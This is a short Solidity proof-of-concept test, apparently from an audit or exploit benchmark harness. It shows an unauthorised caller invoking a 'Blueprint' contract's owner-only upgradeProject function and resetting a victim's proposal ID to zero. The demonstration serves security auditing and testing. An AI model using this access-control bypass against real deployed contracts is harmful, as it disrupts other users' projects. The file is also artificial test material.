// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_490_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        string memory recParam = "base64RecParam";
        string memory serverURL = "https://example.com";

        // Victim creates a project with a proposal request
        address victim = vm.addr(0xB0B);
        vm.prank(victim);
        bytes32 requestID = blueprint.createProjectIDAndProposalRequest(projectId, recParam, serverURL);
        require(requestID != bytes32(0), "proposal request failed");

        // Verify proposal ID is set
        (, bytes32 proposalBefore,) = blueprint.getProjectInfo(projectId);
        assertTrue(proposalBefore != bytes32(0), "proposal ID not set");

        // Unauthorized attacker calls upgradeProject (should be owner-only)
        bytes memory data = abi.encodeWithSelector(blueprint.upgradeProject.selector, projectId);
        bool ok = _bypass("nonOwnerUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        // Forbidden effect: requestProposalID reset to zero
        (, bytes32 proposalAfter,) = blueprint.getProjectInfo(projectId);
        assertEq(proposalAfter, bytes32(0), "proposal ID not reset");
    }
}
